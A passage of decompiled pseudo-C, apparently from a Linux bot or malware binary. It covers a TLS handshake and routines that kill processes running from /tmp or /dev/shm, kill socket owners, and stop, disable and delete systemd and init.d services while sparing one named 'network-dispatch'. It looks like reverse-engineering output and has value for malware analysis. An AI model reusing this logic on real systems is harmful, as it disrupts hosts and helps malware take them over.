                          uStack_14708 = uStack_14850;
                          uStack_14680 = uStack_14848;
                          uStack_14678 = uStack_14830;
                          FUN_00409ac0(&uStack_14740,&uStack_14358,0x25);
                          uStack_14878 = uStack_14740;
                          uStack_14880 = uStack_14738;
                          uStack_14888 = uStack_14730;
                          uStack_14870 = uStack_14728;
                          uStack_14868 = uStack_14720;
                          uStack_14860 = uStack_14718;
                          uStack_14858 = uStack_14710;
                          uStack_14850 = uStack_14708;
                          uStack_14848 = uStack_14680;
                          uStack_14830 = uStack_14678;
                        }
                        FUN_0040a3cc(uVar41,0x16,&uStack_14358,0x25);
                        uStack_145a0 = CONCAT31(uStack_145a0._1_3_,1);
                        FUN_0040a3cc(uVar41,0x14,&uStack_145a0,1);
                        if (iStack_147d8 == 0) {
                          uStack_147b0 = CONCAT44((int)uVar24,uStack_1488c);
                          uStack_147a8 = CONCAT44(uStack_148a4,(int)uVar49);
                          uStack_147a0 = CONCAT44(uVar51,uVar57);
                          uStack_14798 = CONCAT44((int)uVar54,(int)uVar56);
                          uStack_14750 = uVar26;
                          uStack_14748 = uVar17;
                          uVar25 = thunk_FUN_00400290(auStack_14670,&uStack_147b0,0x70);
                          FUN_004097c8(uVar25,auStack_14300);
                          uVar25 = 0x20;
                        }
                        else {
                          uStack_14740 = uStack_14878;
                          uStack_14738 = uStack_14880;
                          uStack_14730 = uStack_14888;
                          uStack_14728 = uStack_14870;
                          uStack_14720 = uStack_14868;
                          uStack_14718 = uStack_14860;
                          uStack_14710 = uStack_14858;
                          uStack_14708 = uStack_14850;
                          uStack_14680 = uStack_14848;
                          uStack_14678 = uStack_14830;
                          uVar25 = thunk_FUN_00400290(auStack_14670,&uStack_14740,0xd0);
                          FUN_00409b30(uVar25,auStack_14300);
                          uVar25 = 0x30;
                        }
                        FUN_0040b6e8(iStack_147d8,&uStack_14330,0x30,"client finished",auStack_14300
                                     ,uVar25,&uStack_144b8,0xc);
                        uStack_14458 = 0xc000014;
                        uStack_14454 = (undefined4)uStack_144b8;
                        uStack_14450 = (undefined4)((ulong)uStack_144b8 >> 0x20);
                        uStack_1444c = (undefined4)uStack_144b0;
                        if (iStack_147d8 == 0) {
                          uStack_147b0 = CONCAT44((int)uVar24,uStack_1488c);
                          uStack_147a8 = CONCAT44(uStack_148a4,(int)uVar49);
                          uStack_147a0 = CONCAT44(uVar51,uVar57);
                          uStack_14798 = CONCAT44((int)uVar54,(int)uVar56);
                          uStack_14750 = uVar26;
                          uStack_14748 = uVar17;
                          FUN_00409758(&uStack_147b0,&uStack_14458,0x10);
                          uStack_1488c = (undefined4)uStack_147b0;
                          uVar24 = uStack_147b0 >> 0x20;
                          uVar49 = uStack_147a8 & 0xffffffff;
                          uStack_148a4 = uStack_147a8._4_4_;
                          uVar56 = uStack_14798 & 0xffffffff;
                          uVar54 = uStack_14798 >> 0x20;
                          uVar17 = uStack_14748;
                          uVar26 = uStack_14750;
                          uVar51 = uStack_147a0._4_4_;
                          uVar57 = (undefined4)uStack_147a0;
                        }
                        else {
                          uStack_14740 = uStack_14878;
                          uStack_14738 = uStack_14880;
                          uStack_14730 = uStack_14888;
                          uStack_14728 = uStack_14870;
                          uStack_14720 = uStack_14868;
                          uStack_14718 = uStack_14860;
                          uStack_14710 = uStack_14858;
                          uStack_14708 = uStack_14850;
                          uStack_14680 = uStack_14848;
                          uStack_14678 = uStack_14830;
                          FUN_00409ac0(&uStack_14740,&uStack_14458,0x10);
                          uStack_14878 = uStack_14740;
                          uStack_14880 = uStack_14738;
                          uStack_14888 = uStack_14730;
                          uStack_14870 = uStack_14728;
                          uStack_14868 = uStack_14720;
                          uStack_14860 = uStack_14718;
                          uStack_14858 = uStack_14710;
                          uStack_14850 = uStack_14708;
                          uStack_14848 = uStack_14680;
                          uStack_14830 = uStack_14678;
                        }
                        uStack_14498 = uVar3;
                        if (iStack_147dc == 0) {
                          uStack_14598 = CONCAT44(uStack_14598._4_4_,uVar3);
                          uStack_14478 = 0x1000030316;
                          uStack_14494 = uStack_14598._4_4_;
                          uStack_14490 = uStack_14590;
                          uStack_14470 = 0;
                          uStack_1446c = 0;
                          FUN_0040aa90(&uStack_143f8,&uStack_14498,0,&uStack_14478,0xd,&uStack_14458
                                       ,0x10,abStack_14250,&lStack_147e8);
                          uStack_14210 = 0x316;
                          uStack_1420e = 3;
                          uStack_1420d = 0;
                          uStack_1420c = CONCAT31(uStack_1420c._1_3_,(char)lStack_147e8);
                          lVar31 = FUN_00443dc0(uVar41,&uStack_14210,5);
                          if (lVar31 != 5) break;
                          pbVar29 = abStack_14250;
                        }
                        else {
                          uStack_14478 = 0x1000030316;
                          uStack_14470 = 0;
                          uStack_14494 = 0;
                          uStack_14490 = 0;
                          uStack_1446c = 0;
                          if (iStack_147e0 == 0x20) {
                            uVar40 = 0x20;
                          }
                          else {
                            uVar40 = 0x10;
                          }
                          FUN_0040ac64(&uStack_143f8,uVar40,&uStack_14498,0,&uStack_14478,0xd,
                                       &uStack_14458,0x10,abStack_14250,&lStack_147e8,uVar49,uVar24,
                                       uVar26,uVar51,uVar54,uVar56,uVar57);
                          uStack_14210 = 0x316;
                          uStack_1420e = 3;
                          uStack_1420d = 0;
                          uStack_1420c = CONCAT31(uStack_1420c._1_3_,(char)lStack_147e8 + '\b');
                          lVar31 = FUN_00443dc0(uVar41,&uStack_14210,5);
                          if (lVar31 != 5) break;
                          uStack_1420c = uStack_1420c & 0xff;
                          uStack_14208 = 0;
                          FUN_00446700(auStack_14203,abStack_14250,lStack_147e8,0x33);
                          pbVar29 = (byte *)((long)&uStack_1420c + 1);
                          lStack_147e8 = lStack_147e8 + 8;
                        }
                        lVar31 = FUN_00443dc0(uVar41,pbVar29,lStack_147e8);
                        if (lVar31 == lStack_147e8) {
                          pcVar43 = (char *)&uStack_12068;
                          bVar11 = false;
                          goto LAB_0040de60;
                        }
                        break;
                      }
                      lVar22 = FUN_00446720(lVar22,lVar22 + uVar21 + 4,(long)(iVar18 + -4) - uVar21,
                                            0x10000);
                      uVar47 = (ulong)(uint)((-4 - (int)uVar21) + iVar18);
                    }
                  }
                }
              }
            }
          }
        }
      }
    }
    goto LAB_0040bec4;
  }
  goto LAB_0040becc;
  while ((bVar11 = bVar39, cStack_147f5 == '\x14' ||
         ((bVar11 = bVar48, cStack_147f5 != '\x16' || (!bVar48))))) {
LAB_0040de60:
    bVar48 = bVar11;
    iVar18 = FUN_0040a570(uVar41,&cStack_147f5,pcVar43,&uStack_147f0,0x2000);
    uVar55 = (undefined4)uVar56;
    uVar52 = (undefined4)uVar54;
    uVar40 = (undefined4)uVar49;
    uVar50 = (undefined4)uVar24;
    if ((iVar18 == -1) || (cStack_147f5 == '\x15')) goto LAB_0040bec4;
  }
  uVar21 = CONCAT62(uStack_147ee,uStack_147f0);
  if (iStack_147dc == 0) {
    if (0xf < uVar21) {
      uStack_14588 = CONCAT44(uStack_14588._4_4_,uVar46);
      uStack_1428c = uStack_14588._4_4_;
      uStack_14288 = uStack_14580;
      uStack_14210 = 0x316;
      uStack_1420e = 3;
      uStack_1420c = (int)uVar21 - 0x10;
      uStack_1420d = (undefined1)(uStack_1420c >> 8);
      uStack_1420c = uStack_1420c & 0xff;
      uStack_14208 = 0;
      uStack_14290 = uVar46;
      iVar18 = FUN_0040a678(&uStack_143d8,&uStack_14290,0,&uStack_14210,0xd,pcVar43);
      if (iVar18 == 0x10) {
        cStack_12060 = (char)uStack_12068;
        goto LAB_0040df34;
      }
    }
  }
  else if (0x17 < uVar21) {
    uVar25 = CONCAT26(uStack_12062,CONCAT24(uStack_12064,uStack_12068));
    uStack_1428c = uStack_12068;
    uStack_14288 = (undefined4)((ulong)uVar25 >> 0x20);
    uStack_14210 = 0x316;
    uStack_1420e = 3;
    iVar18 = (int)uVar21 + -0x18;
    uStack_1420d = (undefined1)((uint)iVar18 >> 8);
    uStack_1420c._1_3_ = (undefined3)uStack_12068;
    uStack_1420c = CONCAT31(uStack_1420c._1_3_,(char)iVar18);
    uStack_14208 = (undefined5)((ulong)uVar25 >> 0x18);
    if (iStack_147e0 == 0x20) {
      uVar25 = 0x20;
    }
    else {
      uVar25 = 0x10;
    }
    uStack_14290 = uVar46;
    iVar18 = FUN_0040a874(&uStack_143d8,uVar25,&uStack_14290,0,&uStack_14210,0xd,&cStack_12060,
                          uVar21 - 8);
    if (iVar18 == 0x10) {
      pcVar43 = &cStack_12060;
LAB_0040df34:
      if ((cStack_12060 == '\x14') && (pcVar43[3] == '\f')) {
        if (iStack_147d8 == 0) {
          uStack_147b0 = CONCAT44(uVar50,uStack_1488c);
          uStack_147a8 = CONCAT44(uStack_148a4,uVar40);
          uStack_147a0 = CONCAT44(uVar51,uVar57);
          uStack_14798 = CONCAT44(uVar52,uVar55);
          uStack_14750 = uVar26;
          uStack_14748 = uVar17;
          uVar26 = thunk_FUN_00400290(auStack_14670,&uStack_147b0,0x70);
          FUN_004097c8(uVar26,&uStack_141d0);
          uVar26 = 0x20;
        }
        else {
          uStack_14740 = uStack_14878;
          uStack_14738 = uStack_14880;
          uStack_14730 = uStack_14888;
          uStack_14728 = uStack_14870;
          uStack_14720 = uStack_14868;
          uStack_14718 = uStack_14860;
          uStack_14710 = uStack_14858;
          uStack_14708 = uStack_14850;
          uStack_14680 = uStack_14848;
          uStack_14678 = uStack_14830;
          uVar26 = thunk_FUN_00400290(auStack_14670,&uStack_14740,0xd0);
          FUN_00409b30(uVar26,&uStack_141d0);
          uVar26 = 0x30;
        }
        FUN_0040b6e8(iStack_147d8,&uStack_14330,0x30,"server finished",&uStack_141d0,uVar26,
                     abStack_14250,0xc);
        lVar31 = 0;
        bVar12 = 0;
        do {
          lVar45 = lVar31 + 4;
          pbVar29 = abStack_14250 + lVar31;
          lVar31 = lVar31 + 1;
          bVar12 = bVar12 | pcVar43[lVar45] ^ *pbVar29;
        } while (lVar31 != 0xc);
        if ((bVar12 == 0) && (piVar42 = (int *)FUN_00439ba0(0x5098), piVar42 != (int *)0x0)) {
          *(short *)(piVar42 + 1) = sVar9;
          *(undefined2 *)((long)piVar42 + 6) = 0x303;
          *(byte *)(piVar42 + 0x1c) = bStack_147f7;
          *piVar42 = iVar16;
          piVar42[0x1d] = uStack_1482c;
          FUN_00446700(piVar42 + 2,&uStack_143f8,lVar22,0x5090);
          FUN_00446700(piVar42 + 0xd,&uStack_143d8,lVar22,0x5064);
          uStack_14598 = CONCAT44(uStack_14598._4_4_,uVar3);
          uVar26 = 0xc;
          if (iStack_147dc != 0) {
            uVar26 = 4;
          }
          thunk_FUN_00400290(piVar42 + 10,&uStack_14598,uVar26);
          uStack_14588 = CONCAT44(uStack_14588._4_4_,uVar46);
          thunk_FUN_00400290(piVar42 + 0x15,&uStack_14588,uVar26);
          piVar42[0x18] = 1;
          piVar42[0x19] = 0;
          piVar42[0x1a] = 1;
          piVar42[0x1b] = 0;
          piVar42[0x1e] = 0;
LAB_0040e670:
          *(undefined2 *)(piVar42 + 0x1f) = 1;
          piVar42[0x20] = 0;
          piVar42[0x21] = 0;
          piVar42[0x422] = 0;
          piVar42[0x423] = 0;
          piVar42[0x1424] = 0;
          piVar42[0x1425] = 0;
          goto LAB_0040e680;
        }
      }
    }
  }
LAB_0040bec4:
  FUN_00443680(uVar41);
LAB_0040becc:
  piVar42 = (int *)0x0;
LAB_0040e680:
  if (local_68 - *(long *)PTR_DAT_0051fb38 == 0) {
    return piVar42;
  }
  FUN_00446880(PTR_DAT_0051fb38,0,&local_68,local_68 - *(long *)PTR_DAT_0051fb38);
}

// ---- FUN_0040ebf0 @ 0040ebf0 ----

bool FUN_0040ebf0(undefined8 param_1,ulong param_2)

{
  bool bVar1;
  int iVar2;
  ulong uVar3;
  
  uVar3 = param_2 & 0xffffffff;
  iVar2 = FUN_00402d08(param_1,param_2,"/usr/lib/");
  if ((((iVar2 == -1) && (iVar2 = FUN_00402d08(param_1,uVar3,"/lib/systemd"), iVar2 == -1)) &&
      (iVar2 = FUN_00402d08(param_1,uVar3,&DAT_004d46e3), iVar2 == -1)) &&
     (((iVar2 = FUN_00402d08(param_1,uVar3,&DAT_004d46ee), iVar2 == -1 &&
       (iVar2 = FUN_00402d08(param_1,uVar3,"/usr/local/"), iVar2 == -1)) &&
      (iVar2 = FUN_00402d08(param_1,uVar3,"/sbin/"), iVar2 == -1)))) {
    iVar2 = FUN_00402d08(param_1,uVar3,"/bin/");
    bVar1 = iVar2 != -1;
  }
  else {
    bVar1 = true;
  }
  return bVar1;
}

// ---- FUN_0040ed28 @ 0040ed28 ----

bool FUN_0040ed28(undefined8 param_1,ulong param_2)

{
  bool bVar1;
  int iVar2;
  ulong uVar3;
  
  if (0 < (int)param_2) {
    uVar3 = param_2 & 0xffffffff;
    iVar2 = FUN_00402d08(param_1,param_2,"/tmp/");
    if ((((iVar2 == -1) && (iVar2 = FUN_00402d08(param_1,uVar3,&DAT_004d4704), iVar2 == -1)) &&
        (iVar2 = FUN_00402d08(param_1,uVar3,"/dev/shm/"), iVar2 == -1)) &&
       (((iVar2 = FUN_00402d08(param_1,uVar3,"/var/run/"), iVar2 == -1 &&
         (iVar2 = FUN_00402d08(param_1,uVar3,"/data/local/tmp"), iVar2 == -1)) &&
        (iVar2 = FUN_00402d08(param_1,uVar3,"/mnt/"), iVar2 == -1)))) {
      iVar2 = FUN_00402d08(param_1,uVar3,&DAT_004d4738);
      bVar1 = iVar2 != -1;
    }
    else {
      bVar1 = true;
    }
    return bVar1;
  }
  return false;
}

// ---- FUN_0040ee1c @ 0040ee1c ----

bool FUN_0040ee1c(undefined8 param_1,ulong param_2)

{
  bool bVar1;
  int iVar2;
  int iVar3;
  
  iVar3 = (int)param_2;
  if (iVar3 < 7) {
    return false;
  }
  iVar2 = FUN_00402d08(param_1,param_2,&DAT_004d473b);
  if (iVar2 == -1) {
    if (iVar3 < 9) {
      if (iVar3 != 8) {
        return false;
      }
    }
    else {
      iVar3 = FUN_00402d08(param_1,param_2 & 0xffffffff,"/dev/shm/");
      if (iVar3 != -1) goto LAB_0040ee54;
    }
    iVar3 = FUN_00402d08(param_1,param_2 & 0xffffffff,"/dev/fd/");
    bVar1 = iVar3 != -1;
  }
  else {
LAB_0040ee54:
    bVar1 = true;
  }
  return bVar1;
}

// ---- FUN_0040f0f4 @ 0040f0f4 ----

void FUN_0040f0f4(undefined8 param_1)

{
  undefined1 *puVar1;
  char cVar2;
  int iVar3;
  ulong uVar4;
  undefined8 uVar5;
  char *pcVar6;
  char local_1238 [512];
  undefined1 auStack_1038 [504];
  undefined8 local_e40;
  long local_38;
  
  local_e40 = 0;
  local_38 = *(long *)PTR_DAT_0051fb38;
  iVar3 = FUN_00402ab0(auStack_1038,"/proc/");
  puVar1 = auStack_1038 + iVar3;
  iVar3 = FUN_00402ab0(puVar1,param_1);
  FUN_00402ab0(puVar1 + iVar3,"/status");
  uVar4 = FUN_00443920(auStack_1038,0);
  if (-1 < (int)uVar4) {
    pcVar6 = local_1238;
    iVar3 = FUN_00443aa0(uVar4,pcVar6,0x1ff);
    FUN_00443680(uVar4 & 0xffffffff);
    if (0 < iVar3) {
      pcVar6[iVar3] = '\0';
      while (*pcVar6 != '\0') {
        iVar3 = FUN_00402a04(pcVar6,"PPid:",5);
        if (iVar3 != 0) {
          for (pcVar6 = pcVar6 + 5; *pcVar6 == ' ' || *pcVar6 == '\t'; pcVar6 = pcVar6 + 1) {
          }
          uVar5 = FUN_0041e860();
          goto LAB_0040f170;
        }
        for (; cVar2 = *pcVar6, cVar2 != '\0' && cVar2 != '\n'; pcVar6 = pcVar6 + 1) {
        }
        if (cVar2 != '\0') {
          pcVar6 = pcVar6 + 1;
        }
      }
    }
  }
  uVar5 = 0;
LAB_0040f170:
  if (local_38 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(uVar5,PTR_DAT_0051fb38,0,local_38 - *(long *)PTR_DAT_0051fb38);
  }
  return;
}

// ---- FUN_0040f23c @ 0040f23c ----

void FUN_0040f23c(int param_1)

{
  int iVar1;
  int iVar2;
  long lVar3;
  long lVar4;
  
  lVar3 = FUN_0044088c("/proc");
  if (lVar3 == 0) {
    return;
  }
  while (lVar4 = FUN_004409a0(lVar3), lVar4 != 0) {
    if ((byte)(*(char *)(lVar4 + 0x13) - 0x30U) < 10) {
      iVar1 = FUN_0040f0f4(lVar4 + 0x13);
      if (iVar1 == param_1) {
        iVar1 = FUN_0041e860(lVar4 + 0x13);
        if (((1 < iVar1) && (iVar2 = FUN_004419c0(), iVar2 != iVar1)) &&
           (iVar2 = FUN_00441a00(), iVar2 != iVar1)) {
          FUN_0041e740(iVar1,9);
        }
      }
    }
  }
  FUN_004406e0(lVar3);
  return;
}

// ---- FUN_0040f54c @ 0040f54c ----

void FUN_0040f54c(undefined8 param_1,int param_2)

{
  undefined1 *puVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  long lVar5;
  long lVar6;
  undefined8 uVar7;
  long lVar8;
  undefined2 auStack_50a8 [32];
  undefined1 auStack_5068 [920];
  undefined8 local_4cd0;
  undefined1 auStack_4068 [4096];
  undefined1 auStack_3068 [4096];
  undefined1 auStack_2068 [4096];
  undefined1 auStack_1068 [4096];
  long local_68;
  
  local_4cd0 = 0;
  local_68 = *(long *)PTR_DAT_0051fb38;
  iVar2 = FUN_00441a00(PTR_DAT_0051fb38,0);
  iVar3 = FUN_00402ab0(auStack_50a8,"socket:[");
  lVar5 = (long)auStack_50a8 + (long)iVar3;
  iVar3 = FUN_00402ab0(lVar5,param_1);
  *(undefined2 *)(lVar5 + iVar3) = 0x5d;
  lVar5 = FUN_0044088c("/proc");
  if (lVar5 != 0) {
LAB_0040f5f8:
    lVar6 = FUN_004409a0(lVar5);
    if (lVar6 != 0) {
      if ((byte)(*(char *)(lVar6 + 0x13) - 0x31U) < 9) {
        lVar6 = lVar6 + 0x13;
        iVar3 = FUN_0041e860(lVar6);
        if ((iVar3 != 1 && iVar3 != param_2) &&
           (iVar4 = FUN_0040f0f4(lVar6), param_2 != iVar4 && iVar2 != iVar4)) {
          iVar4 = FUN_00402ab0(auStack_2068,"/proc/");
          puVar1 = auStack_2068 + iVar4;
          iVar4 = FUN_00402ab0(puVar1,lVar6);
          FUN_00402ab0(puVar1 + iVar4,"/exe");
          uVar7 = FUN_00443ae0(auStack_2068,auStack_1068,0xfff);
          if (0 < (int)uVar7) {
            auStack_1068[(int)uVar7] = 0;
            iVar4 = FUN_00402d08(auStack_1068,uVar7,&DAT_004d71f0);
            if ((iVar4 != -1) ||
               ((0 < DAT_0052c618 && (iVar4 = FUN_00402994(auStack_1068,&DAT_0052c61c), iVar4 != 0))
               )) goto LAB_0040f5f8;
          }
          iVar4 = FUN_00402ab0(auStack_5068,"/proc/");
          puVar1 = auStack_5068 + iVar4;
          iVar4 = FUN_00402ab0(puVar1,lVar6);
          FUN_00402ab0(puVar1 + iVar4,"/fd");
          lVar6 = FUN_0044088c(auStack_5068);
          if (lVar6 != 0) {
            do {
              do {
                do {
                  lVar8 = FUN_004409a0(lVar6);
                  if (lVar8 == 0) goto LAB_0040f790;
                } while (*(char *)(lVar8 + 0x13) == '.');
                iVar4 = FUN_00402ab0(auStack_4068,auStack_5068);
                auStack_4068[iVar4] = 0x2f;
                FUN_00402ab0(auStack_4068 + (long)iVar4 + 1,lVar8 + 0x13);
                iVar4 = FUN_00443ae0(auStack_4068,auStack_3068,0xfff);
              } while (iVar4 < 1);
              auStack_3068[iVar4] = 0;
              iVar4 = FUN_00402994(auStack_3068,auStack_50a8);
            } while (iVar4 == 0);
            FUN_0041e740(iVar3,9);
LAB_0040f790:
            FUN_004406e0(lVar6);
          }
        }
      }
      goto LAB_0040f5f8;
    }
    FUN_004406e0(lVar5);
  }
  if (local_68 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(PTR_DAT_0051fb38,0,local_68 - *(long *)PTR_DAT_0051fb38);
  }
  return;
}

// ---- FUN_0040f804 @ 0040f804 ----

undefined8 FUN_0040f804(void)

{
  long lVar1;
  
  if (DAT_005284e4 < 1) {
    lVar1 = FUN_00443ae0("/proc/self/exe",&DAT_005284e8,0xfff);
    if (lVar1 < 1) {
      return 0;
    }
    DAT_005284e4 = (int)lVar1;
    (&DAT_005284e8)[lVar1] = 0;
  }
  return 1;
}

// ---- FUN_0040fa24 @ 0040fa24 ----

void FUN_0040fa24(void)

{
  int iVar1;
  undefined4 uVar2;
  long lVar3;
  long lVar4;
  long lVar5;
  undefined1 auStack_1658 [512];
  undefined1 auStack_1458 [504];
  undefined8 local_1260;
  undefined1 auStack_1258 [512];
  undefined1 auStack_1058 [4096];
  long local_58;
  
  local_1260 = 0;
  local_58 = *(long *)PTR_DAT_0051fb38;
  lVar3 = FUN_0044088c("/etc/systemd/system",0);
  if (lVar3 == 0) {
    lVar4 = local_58 - *(long *)PTR_DAT_0051fb38;
    if (lVar4 == 0) {
      return;
    }
  }
  else {
LAB_0040fa80:
    lVar4 = FUN_004409a0(lVar3);
    if (lVar4 != 0) {
      if (*(char *)(lVar4 + 0x13) != '.') {
        lVar4 = lVar4 + 0x13;
        lVar5 = FUN_0043cec0(lVar4,".service");
        if (lVar5 != 0) {
          FUN_004467a0(auStack_1658,0x200,2,0x200,"/etc/systemd/system/%s",lVar4);
          iVar1 = FUN_0040f434(auStack_1658,auStack_1058,0xfff);
          if (0 < iVar1) {
            auStack_1058[iVar1] = 0;
            lVar5 = FUN_0043cec0(auStack_1058,"ExecStart");
            if (lVar5 != 0) {
              thunk_FUN_00400290(auStack_1458,0,0x200);
              iVar1 = FUN_0041fd40(lVar5,"ExecStart=%511s",auStack_1458);
              if (iVar1 == 1) {
                uVar2 = thunk_FUN_00400290(auStack_1458);
                iVar1 = FUN_0040ecd4(auStack_1458,uVar2);
                if (iVar1 == 0) {
                  uVar2 = thunk_FUN_00400290(auStack_1458);
                  iVar1 = FUN_0040ed28(auStack_1458,uVar2);
                  if (iVar1 == 0) {
                    uVar2 = thunk_FUN_00400290(auStack_1458);
                    iVar1 = FUN_0040ee1c(auStack_1458,uVar2);
                    if (iVar1 == 0) goto LAB_0040fa80;
                  }
                }
                FUN_004467a0(auStack_1258,0x200,2,0x200,"systemctl stop %s",lVar4);
                FUN_0041fac0(auStack_1258);
                FUN_004467a0(auStack_1258,0x200,2,0x200,"systemctl disable %s",lVar4);
                FUN_0041fac0(auStack_1258);
                FUN_0040f868(auStack_1658);
                FUN_00443ca0(auStack_1658);
              }
            }
          }
        }
      }
      goto LAB_0040fa80;
    }
    lVar4 = local_58 - *(long *)PTR_DAT_0051fb38;
    if (lVar4 == 0) {
      FUN_004406e0(lVar3,0,0);
      return;
    }
  }
  FUN_00446880(PTR_DAT_0051fb38,0,lVar4);
}

// ---- FUN_0040fc5c @ 0040fc5c ----

int FUN_0040fc5c(undefined4 param_1,undefined1 *param_2,int param_3)

{
  int iVar1;
  ulong uVar2;
  undefined1 auStack_78 [64];
  long local_38;
  
  local_38 = *(long *)PTR_DAT_0051fb38;
  FUN_004467a0(auStack_78,0x40,2,0x40,"/proc/%d/comm",param_1);
  uVar2 = FUN_00443920(auStack_78,0);
  if (-1 < (int)uVar2) {
    iVar1 = FUN_00443aa0(uVar2,param_2,(long)(param_3 + -1));
    FUN_00443680(uVar2 & 0xffffffff);
    if (0 < iVar1) {
      if (param_2[(long)iVar1 + -1] == '\n') {
        iVar1 = iVar1 + -1;
      }
      param_2[iVar1] = 0;
      goto LAB_0040fcf0;
    }
    *param_2 = 0;
  }
  iVar1 = 0;
LAB_0040fcf0:
  if (local_38 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(PTR_DAT_0051fb38,0,local_38 - *(long *)PTR_DAT_0051fb38);
  }
  return iVar1;
}

// ---- FUN_0040fd44 @ 0040fd44 ----

int FUN_0040fd44(undefined4 param_1,long param_2,int param_3)

{
  int iVar1;
  ulong uVar2;
  long lVar3;
  undefined1 auStack_78 [64];
  long local_38;
  
  local_38 = *(long *)PTR_DAT_0051fb38;
  FUN_004467a0(auStack_78,0x40,2,0x40,"/proc/%d/cmdline",param_1);
  uVar2 = FUN_00443920(auStack_78,0);
  if (-1 < (int)uVar2) {
    iVar1 = FUN_00443aa0(uVar2,param_2,(long)(param_3 + -1));
    FUN_00443680(uVar2 & 0xffffffff);
    if (0 < iVar1) {
      lVar3 = 0;
      do {
        if (*(char *)(param_2 + lVar3) == '\0') {
          *(undefined1 *)(param_2 + lVar3) = 0x20;
        }
        lVar3 = lVar3 + 1;
      } while ((int)lVar3 < iVar1);
      *(undefined1 *)(param_2 + iVar1) = 0;
      goto LAB_0040fda8;
    }
  }
  iVar1 = 0;
LAB_0040fda8:
  if (local_38 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(PTR_DAT_0051fb38,0,local_38 - *(long *)PTR_DAT_0051fb38);
  }
  return iVar1;
}

// ---- FUN_0040fe34 @ 0040fe34 ----

void FUN_0040fe34(void)

{
  int iVar1;
  undefined4 uVar2;
  int iVar3;
  long lVar4;
  long lVar5;
  undefined1 *puVar6;
  ulong uVar7;
  undefined1 auStack_2078 [1016];
  undefined8 local_1c80;
  undefined1 auStack_1078 [4128];
  long local_58;
  
  local_1c80 = 0;
  local_58 = *(long *)PTR_DAT_0051fb38;
  lVar4 = FUN_0044088c("/etc/systemd/system",0);
  if (lVar4 != 0) {
LAB_0040fe90:
    lVar5 = FUN_004409a0(lVar4);
    if (lVar5 != 0) {
      if (*(char *)(lVar5 + 0x13) != '.') {
        lVar5 = lVar5 + 0x13;
        uVar2 = FUN_00402974(lVar5);
        iVar3 = FUN_00402d08(lVar5,uVar2,"network-dispatch");
        if (iVar3 == -1) {
          uVar2 = FUN_00402974(lVar5);
          iVar3 = FUN_00402d08(lVar5,uVar2,&DAT_004d71f0);
          if (iVar3 == -1) {
            puVar6 = auStack_2078;
            FUN_004467a0(puVar6,0x1000,2,0x1000,"/etc/systemd/system/%s",lVar5);
            iVar3 = FUN_0040ef1c(lVar5);
            if (iVar3 == 0) {
              uVar2 = FUN_00402974(lVar5);
              iVar3 = FUN_00402d08(lVar5,uVar2,".service");
              if (iVar3 == -1) goto LAB_0040fe90;
              uVar7 = FUN_00443920(puVar6,0);
              if ((int)uVar7 == -1) goto LAB_0040fe90;
              iVar3 = FUN_00443aa0(uVar7,auStack_1078,0x3ff);
              FUN_00443680(uVar7 & 0xffffffff);
              if (iVar3 < 1) goto LAB_0040fe90;
              auStack_1078[iVar3] = 0;
              iVar1 = FUN_00402d08(auStack_1078,iVar3,"ExecStart");
              if ((iVar1 == -1) ||
                 (((iVar1 = FUN_00402d08(auStack_1078,iVar3,"/tmp"), iVar1 == -1 &&
                   (iVar1 = FUN_00402d08(auStack_1078,iVar3,"/var/tmp"), iVar1 == -1)) &&
                  (iVar3 = FUN_00402d08(auStack_1078,iVar3,&DAT_004d480a), iVar3 == -1))))
              goto LAB_0040fe90;
            }
            else {
              FUN_00443ca0(puVar6);
              FUN_004467a0(auStack_1078,0x1020,2,0x1020,"%s.wants",puVar6);
              puVar6 = auStack_1078;
            }
            FUN_00443ca0(puVar6);
          }
        }
      }
      goto LAB_0040fe90;
    }
    FUN_004406e0(lVar4);
  }
  lVar4 = FUN_0044088c("/etc/init.d");
  if (lVar4 == 0) {
    lVar5 = local_58 - *(long *)PTR_DAT_0051fb38;
    if (lVar5 == 0) {
      return;
    }
  }
  else {
    while (lVar5 = FUN_004409a0(lVar4), lVar5 != 0) {
      if (*(char *)(lVar5 + 0x13) != '.') {
        lVar5 = lVar5 + 0x13;
        uVar2 = FUN_00402974(lVar5);
        iVar3 = FUN_00402d08(lVar5,uVar2,"network-dispatch");
        if (iVar3 == -1) {
          uVar2 = FUN_00402974(lVar5);
          iVar3 = FUN_00402d08(lVar5,uVar2,&DAT_004d71f0);
          if ((iVar3 == -1) && (iVar3 = FUN_0040ef1c(lVar5), iVar3 != 0)) {
            FUN_004467a0(auStack_1078,0x1000,2,0x1000,"/etc/init.d/%s",lVar5);
            FUN_00443ca0(auStack_1078);
          }
        }
      }
    }
    lVar5 = local_58 - *(long *)PTR_DAT_0051fb38;
    if (lVar5 == 0) {
      FUN_004406e0(lVar4,0,0);
      return;
    }
  }
  FUN_00446880(PTR_DAT_0051fb38,0,lVar5);
}

// ---- FUN_0041043c @ 0041043c ----

void FUN_0041043c(undefined4 param_1)

{
  char *pcVar1;
  int iVar2;
  ulong uVar3;
  undefined8 uVar4;
  long lVar5;
  undefined1 auStack_278 [64];
  undefined1 auStack_238 [512];
  long local_38;
  
  local_38 = *(long *)PTR_DAT_0051fb38;
  FUN_004467a0(auStack_278,0x40,2,0x40,"/proc/%d/stat",param_1);
  uVar3 = FUN_00443920(auStack_278,0);
  if (-1 < (int)uVar3) {
    iVar2 = FUN_00443aa0(uVar3,auStack_238,0x1ff);
    FUN_00443680(uVar3 & 0xffffffff);
    if (0 < iVar2) {
      auStack_238[iVar2] = 0;
      lVar5 = FUN_0043c940(auStack_238,0x29);
      if (lVar5 != 0) {
        do {
          pcVar1 = (char *)(lVar5 + 1);
          lVar5 = lVar5 + 1;
        } while (*pcVar1 == ' ');
        if (*pcVar1 != '\0') {
          do {
            pcVar1 = (char *)(lVar5 + 1);
            lVar5 = lVar5 + 1;
          } while (*pcVar1 == ' ');
        }
        uVar4 = FUN_0041e860();
        goto LAB_00410498;
      }
    }
  }
  uVar4 = 0;
LAB_00410498:
  if (local_38 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(uVar4,PTR_DAT_0051fb38,0,local_38 - *(long *)PTR_DAT_0051fb38);
  }
  return;
}

// ---- FUN_004106e8 @ 004106e8 ----
bool FUN_004106e8(int param_1,char *param_2)

{
  undefined4 *puVar1;
  int iVar2;
